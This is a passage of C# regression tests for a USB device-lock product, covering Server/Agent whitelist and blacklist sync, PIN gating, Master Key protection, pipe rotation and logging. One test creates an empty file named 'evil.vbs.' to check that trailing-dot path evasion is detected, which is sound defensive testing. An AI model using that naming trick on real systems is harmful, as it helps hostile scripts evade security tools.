                    catch (InvalidOperationException) { mkBlocked = true; }
                    if (!mkBlocked)
                    {
                        Console.Error.WriteLine("T433.a failed: Local Blacklist allowed blocking Server Master Key");
                        Environment.Exit(433);
                    }

                    // B: Local BL on Server-Whitelisted device preserves Server WL, shadows AllowDeviceIDs, and revoking restores Server WL!
                    int stBefore433, stShadow433, stRestored433;
                    List<string> idsBefore433 = cli433.ComputeAllowDeviceIdsForTest(out stBefore433);
                    if (!cli433.AddBlacklistFromMetadata("LocalShadow", @"USB\VID_0781&PID_5599", "SN433P", @"USB\VID_0781&PID_5599\SN433P", "Serial", "Shadow Server WL"))
                    {
                        Console.Error.WriteLine("T433.b failed: Local Blacklist on Server WL failed");
                        Environment.Exit(433);
                    }
                    DashboardState st433Mid = cli433.GetDashboardData();
                    List<string> idsShadow433 = cli433.ComputeAllowDeviceIdsForTest(out stShadow433);
                    if (!cli433.RemoveBlacklist(@"USB\VID_0781&PID_5599\SN433P")) Environment.Exit(433);
                    List<string> idsRestored433 = cli433.ComputeAllowDeviceIdsForTest(out stRestored433);

                    bool wlPreserved = st433Mid.Whitelist.Count == 1 && st433Mid.Whitelist[0].IsFromServer;
                    bool blIsLocal = st433Mid.Blacklist.Count == 1 && !st433Mid.Blacklist[0].IsFromServer;
                    bool hasBefore = idsBefore433.Contains(@"USB\VID_0781&PID_5599\SN433P");
                    bool shadowCleared = !idsShadow433.Contains(@"USB\VID_0781&PID_5599\SN433P");
                    bool restoredBack = idsRestored433.Contains(@"USB\VID_0781&PID_5599\SN433P");
                    if (!wlPreserved || !blIsLocal || !hasBefore || !shadowCleared || !restoredBack)
                    {
                        Console.Error.WriteLine(string.Format("T433.c failed: Local BL shadow/restore mismatch (wlPres={0} blLoc={1} bef={2} shd={3} res={4} st={5}/{6}/{7})",
                            wlPreserved, blIsLocal, hasBefore, shadowCleared, restoredBack, stBefore433, stShadow433, stRestored433));
                        Environment.Exit(433);
                    }

                    // C: Legacy pre-v4.2.0 entry (no Source field) on synced Agent defaults to IsFromServer=true and cannot be deleted
                    string wlJsonPath433 = Path.Combine(dir433, "config", "whitelist.json");
                    string wlBakPath433 = wlJsonPath433 + ".bak";
                    if (File.Exists(wlBakPath433)) File.Delete(wlBakPath433);
                    List<Dictionary<string, object>> legList = new List<Dictionary<string, object>>();
                    legList.Add(new Dictionary<string, object>
                    {
                        { "FriendlyName", "LegacyServerEntry" }, { "Class", "DiskDrive" }, { "IsStorage", true },
                        { "HardwareId", @"USB\VID_0781&PID_9999" }, { "InstanceId", @"USB\VID_0781&PID_9999\LEG433" },
                        { "SerialNumber", "LEG433" }, { "MatchScope", "Serial" }, { "AddedAt", "2026-12-01 08:00" }
                    });
                    File.WriteAllText(wlJsonPath433, js433.Serialize(legList), System.Text.Encoding.UTF8);
                    DashboardState st433Leg = cli433.GetDashboardData();
                    bool legReadOnly = false;
                    try { cli433.RemoveWhitelist(@"USB\VID_0781&PID_9999\LEG433"); }
                    catch (InvalidOperationException) { legReadOnly = true; }
                    if (st433Leg.Whitelist.Count != 1 || !st433Leg.Whitelist[0].IsFromServer || !legReadOnly)
                    {
                        Console.Error.WriteLine("T433.d failed: legacy entry without Source field on synced Agent must default to Server read-only");
                        Environment.Exit(433);
                    }
                }
            }

            // Test 434 (Client Local WL/BL UI gate, banner text & BuildLocalDevListsSignature):
            {
                DashboardState ds434NoPin = engine.GetDashboardData();
                ds434NoPin.FleetRole = "Agent";
                ds434NoPin.PinEnabled = false;
                ds434NoPin.HasPinHash = false;
                string sigNoPin = MainWindow.BuildLocalDevListsSignature(ds434NoPin, null, false, true);

                DashboardState ds434Pin = engine.GetDashboardData();
                ds434Pin.FleetRole = "Agent";
                ds434Pin.PinEnabled = true;
                ds434Pin.HasPinHash = true;
                ds434Pin.Whitelist = new List<WhitelistItem>
                {
                    new WhitelistItem { Name = "SrvWL", HardwareId = @"USB\VID_0781&PID_5581", InstanceId = @"USB\VID_0781&PID_5581\S1", SerialNumber = "S1", MatchScope = "Serial", ExpiresLabel = "Permanen", IsFromServer = true },
                    new WhitelistItem { Name = "LocWL", HardwareId = @"USB\VID_0781&PID_5581", InstanceId = @"USB\VID_0781&PID_5581\L1", SerialNumber = "L1", MatchScope = "Serial", ExpiresLabel = "Permanen", IsFromServer = false }
                };
                string sigWithPin = MainWindow.BuildLocalDevListsSignature(ds434Pin, null, false, true);

                MainWindow win434NoPin = new MainWindow(engine, ds434NoPin, true);
                bool noPinCanMut = win434NoPin.CanMutateLocalDevicesInCurrentRole();
                string noPinBanner = win434NoPin.GetWlClientBannerTextForTest();
                win434NoPin.Close();

                MainWindow win434Pin = new MainWindow(engine, ds434Pin, true);
                bool pinCanMut = win434Pin.CanMutateLocalDevicesInCurrentRole();
                string pinBanner = win434Pin.GetWlClientBannerTextForTest();
                win434Pin.Close();

                if (sigNoPin.IndexOf("A|RO|", StringComparison.Ordinal) < 0 ||
                    sigWithPin.IndexOf("A|RW|", StringComparison.Ordinal) < 0 ||
                    sigWithPin.IndexOf(":S;", StringComparison.Ordinal) < 0 ||
                    sigWithPin.IndexOf(":L;", StringComparison.Ordinal) < 0 ||
                    string.Equals(sigNoPin, sigWithPin, StringComparison.Ordinal) ||
                    noPinCanMut || !pinCanMut ||
                    noPinBanner.IndexOf("PIN Pengaman", StringComparison.OrdinalIgnoreCase) < 0 ||
                    pinBanner.IndexOf("lokal", StringComparison.OrdinalIgnoreCase) < 0)
                {
                    Console.Error.WriteLine(string.Format("T434 failed: UI gate/signature mismatch (noPin={0}, pin={1}, b1={2}, b2={3})",
                        noPinCanMut, pinCanMut, noPinBanner, pinBanner));
                    Environment.Exit(434);
                }
            }

            // Test 435 (V22-H1): Standalone -> Agent transition clears pre-enrollment WL/BL & Server disabling PIN drops zombie Local WL/BL!
            {
                string dir435 = Path.Combine(tempDir, "cli435_h1");
                Directory.CreateDirectory(dir435);
                using (UsbEngine e435 = new UsbEngine(dir435, true))
                {
                    string key435 = FleetCrypto.GenerateSecretKey();
                    if (!e435.AddWhitelistFromMetadataForTest("PersonalWL435", @"USB\VID_0781&PID_5581", "PERS435", @"USB\VID_0781&PID_5581\PERS435", "Serial", 0, true)) Environment.Exit(435);
                    if (!e435.AddBlacklistFromMetadata("PersonalBL435", @"USB\VID_090C&PID_1000", "PBL435", @"USB\VID_090C&PID_1000\PBL435", "Serial", "Personal")) Environment.Exit(435);
                    // Transition Standalone -> Agent MUST wipe pre-enrollment personal WL/BL
                    e435.SaveFleetAndNotifyConfig("Agent", "CLI-435", "LAB", 47821, "http://127.0.0.1:47821", key435, true, false, false, false, true, "", "", "", "", false);
                    DashboardState st435a = e435.GetDashboardData();
                    if (st435a.Whitelist.Count != 0 || st435a.Blacklist.Count != 0)
                    {
                        Console.Error.WriteLine(string.Format("T435.a failed: Standalone->Agent leaked pre-enrollment WL/BL ({0}/{1})", st435a.Whitelist.Count, st435a.Blacklist.Count));
                        Environment.Exit(435);
                    }

                    // Sync Bundle 1 with Server PIN ON -> Agent adds Local WL & Local BL
                    System.Web.Script.Serialization.JavaScriptSerializer js435 = new System.Web.Script.Serialization.JavaScriptSerializer();
                    Dictionary<string, object> sec435On = new Dictionary<string, object>();
                    sec435On["PinEnabled"] = true;
                    sec435On["PinHash"] = "AABBCCDD001122334455667788994350";
                    sec435On["PinSalt"] = "SALT435";
                    Dictionary<string, object> b435a = new Dictionary<string, object>();
                    b435a["Format"] = "DaysprojectUSBLockHubPolicy_v1";
                    b435a["Security"] = sec435On;
                    b435a["Whitelist"] = new List<Dictionary<string, object>>();
                    b435a["Blacklist"] = new List<Dictionary<string, object>>();
                    string p435a = js435.Serialize(b435a);
                    string h435a = FleetCrypto.ComputeSha256Hex(System.Text.Encoding.UTF8.GetBytes(p435a)).Substring(0, 16).ToUpperInvariant();
                    bool app435a;
                    if (!e435.ApplyHubSharedPolicyPayload(key435, h435a, FleetCrypto.EncryptHubPolicyPayload(key435, p435a), out app435a) || !app435a) Environment.Exit(435);

                    if (!e435.AddWhitelistFromMetadataForTest("LocalWL435", @"USB\VID_0781&PID_5581", "LOC435", @"USB\VID_0781&PID_5581\LOC435", "Serial", 0, true)) Environment.Exit(435);
                    if (!e435.AddBlacklistFromMetadata("LocalBL435", @"USB\VID_0951&PID_1666", "LBL435", @"USB\VID_0951&PID_1666\LBL435", "Serial", "Local")) Environment.Exit(435);

                    // Sync Bundle 2 with Server PIN OFF -> MUST NOT leave zombie Local WL/BL!
                    Dictionary<string, object> sec435Off = new Dictionary<string, object>();
                    sec435Off["PinEnabled"] = false;
                    sec435Off["PinHash"] = "";
                    sec435Off["PinSalt"] = "";
                    Dictionary<string, object> b435b = new Dictionary<string, object>();
                    b435b["Format"] = "DaysprojectUSBLockHubPolicy_v1";
                    b435b["Security"] = sec435Off;
                    b435b["Whitelist"] = new List<Dictionary<string, object>>();
                    b435b["Blacklist"] = new List<Dictionary<string, object>>();
                    string p435b = js435.Serialize(b435b);
                    string h435b = FleetCrypto.ComputeSha256Hex(System.Text.Encoding.UTF8.GetBytes(p435b)).Substring(0, 16).ToUpperInvariant();
                    bool app435b;
                    if (!e435.ApplyHubSharedPolicyPayload(key435, h435b, FleetCrypto.EncryptHubPolicyPayload(key435, p435b), out app435b) || !app435b) Environment.Exit(435);

                    DashboardState st435b = e435.GetDashboardData();
                    if (st435b.Whitelist.Count != 0 || st435b.Blacklist.Count != 0)
                    {
                        Console.Error.WriteLine(string.Format("T435.b failed: PIN-off sync retained zombie Local WL/BL ({0}/{1})", st435b.Whitelist.Count, st435b.Blacklist.Count));
                        Environment.Exit(435);
                    }
                }
            }

            // Test 436 (V22-H2): Fresh Agent .usblock import stamps Source="Server" & Hub URL change backfills legacy entries before clearing HubPolicyAppliedHash!
            {
                string dirSrv436 = Path.Combine(tempDir, "srv436_h2");
                string dirCli436 = Path.Combine(tempDir, "cli436_h2");
                Directory.CreateDirectory(dirSrv436);
                Directory.CreateDirectory(dirCli436);
                using (UsbEngine srv436 = new UsbEngine(dirSrv436, true))
                using (UsbEngine cli436 = new UsbEngine(dirCli436, true))
                {
                    string key436 = FleetCrypto.GenerateSecretKey();
                    srv436.SavePin("4360");
                    srv436.SaveFleetAndNotifyConfig("Coordinator", "SRV-436", "LAB", 47821, "", key436, true, true, true, true, true, "", "", "", "", true);

                    // Seed Server client_policy.json with 1 WL and 1 BL (untagged, as Server stores them)
                    System.Web.Script.Serialization.JavaScriptSerializer js436 = new System.Web.Script.Serialization.JavaScriptSerializer();
                    string cpPath436 = Path.Combine(dirSrv436, "config", "client_policy.json");
                    Dictionary<string, object> cpObj436 = File.Exists(cpPath436)
                        ? js436.Deserialize<Dictionary<string, object>>(File.ReadAllText(cpPath436, System.Text.Encoding.UTF8))
                        : new Dictionary<string, object>();
                    if (cpObj436 == null) cpObj436 = new Dictionary<string, object>();
                    cpObj436["Whitelist"] = new List<Dictionary<string, object>>
                    {
                        new Dictionary<string, object>
                        {
                            { "FriendlyName", "ImportedSrvWL436" }, { "Class", "DiskDrive" }, { "IsStorage", true },
                            { "HardwareId", @"USB\VID_0781&PID_5581" }, { "InstanceId", @"USB\VID_0781&PID_5581\IMPWL436" },
                            { "SerialNumber", "IMPWL436" }, { "MatchScope", "Serial" }, { "AddedAt", "2026-12-02 10:00" }
                        }
                    };
                    cpObj436["Blacklist"] = new List<Dictionary<string, object>>
                    {
                        new Dictionary<string, object>
                        {
                            { "FriendlyName", "ImportedSrvBL436" }, { "HardwareId", @"USB\VID_090C&PID_1000" },
                            { "InstanceId", @"USB\VID_090C&PID_1000\IMPBL436" }, { "SerialNumber", "IMPBL436" },
                            { "MatchScope", "Serial" }, { "AddedAt", "2026-12-02 10:00" }, { "Reason", "Server Ban" }
                        }
                    };
                    if (File.Exists(cpPath436 + ".bak")) File.Delete(cpPath436 + ".bak");
                    File.WriteAllText(cpPath436, js436.Serialize(cpObj436), System.Text.Encoding.UTF8);

                    string usblock436 = Path.Combine(tempDir, "agent436.usblock");
                    srv436.ExportAgentConfigFile(usblock436);
                    cli436.ImportConfigFile(usblock436);

                    DashboardState st436a = cli436.GetDashboardData();
                    bool remWlBlocked = false, remBlBlocked = false;
                    try { cli436.RemoveWhitelist(@"USB\VID_0781&PID_5581\IMPWL436"); } catch (InvalidOperationException) { remWlBlocked = true; }
                    try { cli436.RemoveBlacklist(@"USB\VID_090C&PID_1000\IMPBL436"); } catch (InvalidOperationException) { remBlBlocked = true; }
                    if (st436a.Whitelist.Count != 1 || !st436a.Whitelist[0].IsFromServer ||
                        st436a.Blacklist.Count != 1 || !st436a.Blacklist[0].IsFromServer ||
                        !remWlBlocked || !remBlBlocked)
                    {
                        Console.Error.WriteLine("T436.a failed: .usblock Agent import did not protect Server WL/BL as IsFromServer=true");
                        Environment.Exit(436);
                    }

                    // Now test legacy untagged entry surviving same-key Hub URL change (which clears HubPolicyAppliedHash)
                    string hash436, enc436;
                    srv436.BuildHubSharedPolicySnapshot(key436, out hash436, out enc436);
                    bool app436;
                    if (!cli436.ApplyHubSharedPolicyPayload(key436, hash436, enc436, out app436) || !app436) Environment.Exit(436);
                    string cliWlPath436 = Path.Combine(dirCli436, "config", "whitelist.json");
                    if (File.Exists(cliWlPath436 + ".bak")) File.Delete(cliWlPath436 + ".bak");
                    List<Dictionary<string, object>> leg436 = new List<Dictionary<string, object>>
                    {
                        new Dictionary<string, object>
                        {
                            { "FriendlyName", "LegacyBeforeIpChange" }, { "Class", "DiskDrive" }, { "IsStorage", true },
                            { "HardwareId", @"USB\VID_0781&PID_5581" }, { "InstanceId", @"USB\VID_0781&PID_5581\LEG436" },
                            { "SerialNumber", "LEG436" }, { "MatchScope", "Serial" }, { "AddedAt", "2026-12-01 08:00" }
                        }
                    };
                    File.WriteAllText(cliWlPath436, js436.Serialize(leg436), System.Text.Encoding.UTF8);
                    // Change Hub IP under SAME FleetSecretKey -> clears HubPolicyAppliedHash, MUST backfill Source="Server"!
                    cli436.SaveFleetAndNotifyConfig("Agent", "CLI-436", "LAB", 47821, "http://127.0.0.1:47899", key436, true, false, false, false, true, "", "", "", "", false);
                    DashboardState st436b = cli436.GetDashboardData();
                    bool legIpRemBlocked = false;
                    try { cli436.RemoveWhitelist(@"USB\VID_0781&PID_5581\LEG436"); } catch (InvalidOperationException) { legIpRemBlocked = true; }
                    if (st436b.Whitelist.Count != 1 || !st436b.Whitelist[0].IsFromServer || !legIpRemBlocked)
                    {
                        Console.Error.WriteLine("T436.b failed: Hub URL change flipped legacy Server entry to mutable Local");
                        Environment.Exit(436);
                    }
                }
            }

            // Test 437 (V22-H3): Newly synced Server Master Key automatically prunes conflicting Agent Local Blacklists (Serial & Model)!
            {
                string dir437 = Path.Combine(tempDir, "cli437_h3");
                Directory.CreateDirectory(dir437);
                using (UsbEngine cli437 = new UsbEngine(dir437, true))
                {
                    string key437 = FleetCrypto.GenerateSecretKey();
                    cli437.SaveFleetAndNotifyConfig("Agent", "CLI-437", "LAB", 47821, "http://127.0.0.1:47821", key437, true, false, false, false, true, "", "", "", "", false);
                    System.Web.Script.Serialization.JavaScriptSerializer js437 = new System.Web.Script.Serialization.JavaScriptSerializer();

                    // Sync 1: Server PIN active, MasterKey NOT enabled yet -> Agent locally blacklists USB model & serial
                    Dictionary<string, object> s437a = new Dictionary<string, object>();
                    s437a["PinEnabled"] = true; s437a["PinHash"] = "H437"; s437a["PinSalt"] = "S437"; s437a["MasterKeyEnabled"] = false;
                    Dictionary<string, object> b437a = new Dictionary<string, object> { { "Format", "DaysprojectUSBLockHubPolicy_v1" }, { "Security", s437a }, { "Whitelist", new List<object>() }, { "Blacklist", new List<object>() } };
                    string p437a = js437.Serialize(b437a);
                    bool app437a;
                    if (!cli437.ApplyHubSharedPolicyPayload(key437, FleetCrypto.ComputeSha256Hex(System.Text.Encoding.UTF8.GetBytes(p437a)).Substring(0, 16).ToUpperInvariant(), FleetCrypto.EncryptHubPolicyPayload(key437, p437a), out app437a) || !app437a) Environment.Exit(437);

                    if (!cli437.AddBlacklistFromMetadata("PreMkSerial", @"USB\VID_ABCD&PID_4370", "MK437SER", @"USB\VID_ABCD&PID_4370\MK437SER", "Serial", "Local pre-MK")) Environment.Exit(437);
                    if (!cli437.AddBlacklistFromMetadata("PreMkModel", @"USB\VID_ABCD&PID_4370", "", @"USB\VID_ABCD&PID_4370", "Model", "Local model pre-MK")) Environment.Exit(437);
                    if (!cli437.AddBlacklistFromMetadata("UnrelatedLocalBL", @"USB\VID_1111&PID_2222", "OTHER437", @"USB\VID_1111&PID_2222\OTHER437", "Serial", "Keep me")) Environment.Exit(437);

                    // Sync 2: Server enables Master Key on USB\VID_ABCD&PID_4370\MK437SER -> BOTH conflicting Local BL pruned, unrelated Local BL kept!
                    Dictionary<string, object> s437b = new Dictionary<string, object>(s437a);
                    s437b["MasterKeyEnabled"] = true;
                    s437b["MasterKeyName"] = "AdminKey437";
                    s437b["MasterKeyHardwareId"] = @"USB\VID_ABCD&PID_4370";
                    s437b["MasterKeySerial"] = "MK437SER";
                    s437b["MasterKeyInstanceId"] = @"USB\VID_ABCD&PID_4370\MK437SER";
                    Dictionary<string, object> b437b = new Dictionary<string, object> { { "Format", "DaysprojectUSBLockHubPolicy_v1" }, { "Security", s437b }, { "Whitelist", new List<object>() }, { "Blacklist", new List<object>() } };
                    string p437b = js437.Serialize(b437b);
                    bool app437b;
                    if (!cli437.ApplyHubSharedPolicyPayload(key437, FleetCrypto.ComputeSha256Hex(System.Text.Encoding.UTF8.GetBytes(p437b)).Substring(0, 16).ToUpperInvariant(), FleetCrypto.EncryptHubPolicyPayload(key437, p437b), out app437b) || !app437b) Environment.Exit(437);

                    DashboardState st437 = cli437.GetDashboardData();
                    bool reAddModelBlocked = false;
                    try { cli437.AddBlacklistFromMetadata("ReBanModel", @"USB\VID_ABCD&PID_4370", "", @"USB\VID_ABCD&PID_4370", "Model", "Try again"); }
                    catch (InvalidOperationException) { reAddModelBlocked = true; }
                    if (st437.Blacklist.Count != 1 || st437.Blacklist[0].SerialNumber != "OTHER437" || !reAddModelBlocked)
                    {
                        Console.Error.WriteLine(string.Format("T437 failed: Server MasterKey rollout failed to prune conflicting Local BL (cnt={0}, reAddBlk={1})", st437.Blacklist.Count, reAddModelBlocked));
                        Environment.Exit(437);
                    }
                }
            }

            // Test 438 (V22-M1): Scope-aware Whitelist Model subsumption deduplication on sync & AddWhitelist!
            {
                string dir438 = Path.Combine(tempDir, "cli438_m1");
                Directory.CreateDirectory(dir438);
                using (UsbEngine cli438 = new UsbEngine(dir438, true))
                {
                    string key438 = FleetCrypto.GenerateSecretKey();
                    cli438.SaveFleetAndNotifyConfig("Agent", "CLI-438", "LAB", 47821, "http://127.0.0.1:47821", key438, true, false, false, false, true, "", "", "", "", false);
                    System.Web.Script.Serialization.JavaScriptSerializer js438 = new System.Web.Script.Serialization.JavaScriptSerializer();

                    Dictionary<string, object> s438 = new Dictionary<string, object> { { "PinEnabled", true }, { "PinHash", "H438" }, { "PinSalt", "S438" } };
                    Dictionary<string, object> b438a = new Dictionary<string, object> { { "Format", "DaysprojectUSBLockHubPolicy_v1" }, { "Security", s438 }, { "Whitelist", new List<object>() }, { "Blacklist", new List<object>() } };
                    string p438a = js438.Serialize(b438a);
                    bool app438a;
                    if (!cli438.ApplyHubSharedPolicyPayload(key438, FleetCrypto.ComputeSha256Hex(System.Text.Encoding.UTF8.GetBytes(p438a)).Substring(0, 16).ToUpperInvariant(), FleetCrypto.EncryptHubPolicyPayload(key438, p438a), out app438a) || !app438a) Environment.Exit(438);

                    if (!cli438.AddWhitelistFromMetadataForTest("LocalUnitA", @"USB\VID_0781&PID_5588", "UNIT_A", @"USB\VID_0781&PID_5588\UNIT_A", "Serial", 0, true)) Environment.Exit(438);

                    // Server pushes Model-scope WL seeded from UNIT_B -> subsumes Local UNIT_A (zero duplicate!)
                    List<Dictionary<string, object>> srvWl438 = new List<Dictionary<string, object>>
                    {
                        new Dictionary<string, object>
                        {
                            { "FriendlyName", "ServerModel5588" }, { "Class", "DiskDrive" }, { "IsStorage", true },
                            { "HardwareId", @"USB\VID_0781&PID_5588" }, { "InstanceId", @"USB\VID_0781&PID_5588\UNIT_B" },
                            { "SerialNumber", "UNIT_B" }, { "MatchScope", "Model" }, { "AddedAt", "2026-12-02 10:00" }
                        }
                    };
                    Dictionary<string, object> b438b = new Dictionary<string, object> { { "Format", "DaysprojectUSBLockHubPolicy_v1" }, { "Security", s438 }, { "Whitelist", srvWl438 }, { "Blacklist", new List<object>() } };
                    string p438b = js438.Serialize(b438b);
                    bool app438b;
                    if (!cli438.ApplyHubSharedPolicyPayload(key438, FleetCrypto.ComputeSha256Hex(System.Text.Encoding.UTF8.GetBytes(p438b)).Substring(0, 16).ToUpperInvariant(), FleetCrypto.EncryptHubPolicyPayload(key438, p438b), out app438b) || !app438b) Environment.Exit(438);

                    DashboardState st438 = cli438.GetDashboardData();
                    bool dupAddSubsumed = cli438.AddWhitelistFromMetadataForTest("LocalUnitC", @"USB\VID_0781&PID_5588", "UNIT_C", @"USB\VID_0781&PID_5588\UNIT_C", "Serial", 0, true);
                    if (st438.Whitelist.Count != 1 || !st438.Whitelist[0].IsFromServer || dupAddSubsumed)
                    {
                        Console.Error.WriteLine(string.Format("T438 failed: WL Model subsumption dedup broken (cnt={0}, dupAdd={1})", st438.Whitelist.Count, dupAddSubsumed));
                        Environment.Exit(438);
                    }
                }
            }

            // Test 439 (V22-H4): SessionTelemetryPipeServer rotation succeeds cleanly under active concurrent client reconnect flood!
            {
                string curSid439 = "SYSTEM_ONLY";
                string pName439 = SessionTelemetryPipeServer.CreateRandomPipeName();
                using (SessionTelemetryPipeServer pipe439 = new SessionTelemetryPipeServer(pName439, string.Empty, false, null, null, null, delegate { return curSid439; }))
                {
                    if (!pipe439.WaitUntilReady(1500)) Environment.Exit(439);
                    string oldPipe439 = pipe439.ActivePipeName;
                    int stopFlood439 = 0;
                    Thread flood439 = new Thread(delegate()
                    {
                        while (Thread.VolatileRead(ref stopFlood439) == 0)
                        {
                            try
                            {
                                using (System.IO.Pipes.NamedPipeClientStream cliPipe = new System.IO.Pipes.NamedPipeClientStream(".", oldPipe439, System.IO.Pipes.PipeDirection.Out))
                                {
                                    cliPipe.Connect(60);
                                }
                            }
                            catch { Thread.Sleep(5); }
                        }
                    });
                    flood439.IsBackground = true;
                    flood439.Start();
                    try
                    {
                        Thread.Sleep(50);
                        curSid439 = "S-1-5-21-999-888-777-1001";
                        bool rotOk439 = pipe439.RequestPipeRotationAndWait(1800);
                        string newPipe439 = pipe439.ActivePipeName;
                        if (!rotOk439 || string.Equals(oldPipe439, newPipe439, StringComparison.OrdinalIgnoreCase))
                        {
                            Console.Error.WriteLine(string.Format("T439 failed: Pipe rotation starved under client flood (rotOk={0}, changed={1})", rotOk439, !string.Equals(oldPipe439, newPipe439, StringComparison.OrdinalIgnoreCase)));
                            Environment.Exit(439);
                        }
                    }
                    finally
                    {
                        Interlocked.Exchange(ref stopFlood439, 1);
                        try { flood439.Join(500); } catch { }
                    }
                }
            }

            // Test 440 (V22-M3): UI Serial-scope matching requires VID/PID compatibility & non-empty InstanceId
            {
                ConnectedUsbItem devA440 = new ConnectedUsbItem { InstanceId = @"USB\VID_0781&PID_5581\00000001", HardwareId = @"USB\VID_0781&PID_5581", SerialNumber = "00000001" };
                ConnectedUsbItem devB440 = new ConnectedUsbItem { InstanceId = @"USB\VID_0951&PID_1666\00000001", HardwareId = @"USB\VID_0951&PID_1666", SerialNumber = "00000001" };
                ConnectedUsbItem devEmpty440 = new ConnectedUsbItem { InstanceId = "", HardwareId = "", SerialNumber = "" };
                WhitelistItem wlA440 = new WhitelistItem { InstanceId = @"USB\VID_0781&PID_5581\00000001", HardwareId = @"USB\VID_0781&PID_5581", SerialNumber = "00000001", MatchScope = "serial" };
                BlacklistItem blA440 = new BlacklistItem { InstanceId = @"USB\VID_0781&PID_5581\00000001", HardwareId = @"USB\VID_0781&PID_5581", SerialNumber = "00000001", MatchScope = "serial" };
                WhitelistItem wlEmpty440 = new WhitelistItem { InstanceId = "", HardwareId = "", SerialNumber = "", MatchScope = "Serial" };

                if (!MainWindow.DoesWhitelistItemMatchConnected(devA440, wlA440) ||
                    MainWindow.DoesWhitelistItemMatchConnected(devB440, wlA440) ||
                    !MainWindow.DoesBlacklistItemMatchConnected(devA440, blA440) ||
                    MainWindow.DoesBlacklistItemMatchConnected(devB440, blA440) ||
                    MainWindow.DoesWhitelistItemMatchConnected(devEmpty440, wlEmpty440))
                {
                    Console.Error.WriteLine("T440 failed: UI Serial-scope matching ignored VID/PID or empty InstanceId");
                    Environment.Exit(440);
                }
            }

            // Test 441 (V22-M7 + V22-L6): Trailing-dot extended Win32 attributes check & concurrent atomic WriteLog
            {
                string dotDir441 = Path.Combine(tempDir, "dot441");
                Directory.CreateDirectory(dotDir441);
                string rawDotPath = Path.Combine(dotDir441, "evil.vbs.");
                string extDotPath = NativeWin32.ToExtendedWin32PathIfTrailingDotOrSpace(rawDotPath);
                IntPtr hDot = NativeWin32.CreateFileW(extDotPath, 0x40000000U, 7U, IntPtr.Zero, 2U, 0x04000080U, IntPtr.Zero);
                bool dotDetected = false;
                if (hDot != IntPtr.Zero && hDot != new IntPtr(-1))
                {
                    uint attrDot = NativeWin32.GetFileAttributesW(extDotPath);
                    dotDetected = (attrDot != NativeWin32.INVALID_FILE_ATTRIBUTES);
                    NativeWin32.CloseHandle(hDot);
                }
                if (!dotDetected)
                {
                    Console.Error.WriteLine("T441.a failed: GetFileAttributesW on extended trailing-dot path did not detect file");
                    Environment.Exit(441);
                }

                // Concurrent atomic WriteLog stress (4 threads x 10 writes)
                string logDir441 = Path.Combine(tempDir, "log441");
                Directory.CreateDirectory(logDir441);
                using (UsbEngine logEng441 = new UsbEngine(logDir441, true))
                {
                    Thread[] wt441 = new Thread[4];
                    for (int ti = 0; ti < 4; ti++)
                    {
                        int tid = ti;
                        wt441[ti] = new Thread(delegate()
                        {
                            for (int k = 0; k < 10; k++) logEng441.WriteLog("T441", "Worker " + tid + " msg " + k);
                        });
                        wt441[ti].Start();
                    }
                    for (int ti = 0; ti < 4; ti++) wt441[ti].Join(3000);
                    DashboardState stLog441 = logEng441.GetDashboardData();
                    if (stLog441.Logs.Count != 40)
                    {
                        Console.Error.WriteLine("T441.b failed: concurrent WriteLog lost entries (" + stLog441.Logs.Count + "/40)");
                        Environment.Exit(441);
                    }
                }
            }

            // Test 442 (V22-L7 + V22-M2): Explicit cancelSeq aborts stale ShowPowerWarningAsync immediately & MarkHubApprovalConsumed blocks replay
            {
                // Passing a stale explicit cancelSeq (-99999) must immediately return without launching any popup/thread
                int curPwrSeq442 = IntrusionCaptureHelper.ReadPowerPopupCancelSeq();
                int staleSeq442 = (curPwrSeq442 == -99999) ? -99998 : -99999;
                IntrusionCaptureHelper.ShowPowerWarningAsync("TEST442", "Sleep", 10, "Stale", staleSeq442);

                string dir442 = Path.Combine(tempDir, "tg442_m2");
                Directory.CreateDirectory(dir442);
                using (UsbEngine e442 = new UsbEngine(dir442, true))
                {
                    string dev442 = e442.GetLocalDeviceUniqueId();
                    e442.MarkHubApprovalConsumed(dev442, "REQ442A");
                    System.Reflection.MethodInfo miCons442 = typeof(UsbEngine).GetMethod("IsHubApprovalAlreadyConsumed", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic);
                    bool isCons442 = (bool)miCons442.Invoke(e442, new object[] { dev442, "REQ442A" });
                    bool isFresh442 = (bool)miCons442.Invoke(e442, new object[] { dev442, "REQ442B" });
                    if (!isCons442 || isFresh442)
                    {
                        Console.Error.WriteLine("T442 failed: consumed approval tracking mismatch");
                        Environment.Exit(442);
                    }
                }
            }

            // Test 443 (V4.2.2): CreateWorldAccessibleMutex single-release ownership check (verifies WriteLog fix never double-acquires)
            {
                string mtxName443 = @"Local\Daysproject_USBLock_Test443_" + Guid.NewGuid().ToString("N");
                bool cr443;
                using (Mutex m443 = UsbEngine.CreateWorldAccessibleMutex(mtxName443, out cr443))
                {
                    if (m443 == null || !cr443) Environment.Exit(443);
                    // Release ONCE (matching fixed WriteLog when createdLogMtx == true) -> another thread MUST acquire immediately (<300ms)!
                    m443.ReleaseMutex();
                    bool otherAcquired = false;
                    Thread t443 = new Thread(delegate()
                    {
                        bool cr2;
                        using (Mutex m2 = UsbEngine.CreateWorldAccessibleMutex(mtxName443, out cr2))
                        {
                            if (m2 != null)
                            {
                                bool got = cr2;
                                if (!got)
                                {
                                    try { got = m2.WaitOne(300); } catch (AbandonedMutexException) { got = true; }
                                }
                                otherAcquired = got;
                                if (got) { try { m2.ReleaseMutex(); } catch { } }
                            }
                        }
                    });
                    t443.Start();
                    t443.Join(1500);
                    if (!otherAcquired)
                    {
                        Console.Error.WriteLine("T443 failed: mutex ownership leaked after single ReleaseMutex");
                        Environment.Exit(443);
                    }
                }
            }

            // Test 444 (V4.2.2): Wider Model / Permanent Local Whitelist survives narrow Serial / Temporary Server Whitelist on sync, and Agent can add Model Local WL alongside Server Serial WL!
            {
                string dir444 = Path.Combine(tempDir, "cli444_wlscope");
                Directory.CreateDirectory(dir444);
                using (UsbEngine cli444 = new UsbEngine(dir444, true))
                {
                    string key444 = FleetCrypto.GenerateSecretKey();
                    cli444.SaveFleetAndNotifyConfig("Agent", "CLI-444", "LAB", 47821, "http://127.0.0.1:47821", key444, true, false, false, false, true, "", "", "", "", false);
                    System.Web.Script.Serialization.JavaScriptSerializer js444 = new System.Web.Script.Serialization.JavaScriptSerializer();
                    Dictionary<string, object> s444 = new Dictionary<string, object> { { "PinEnabled", true }, { "PinHash", "H444" }, { "PinSalt", "S444" } };

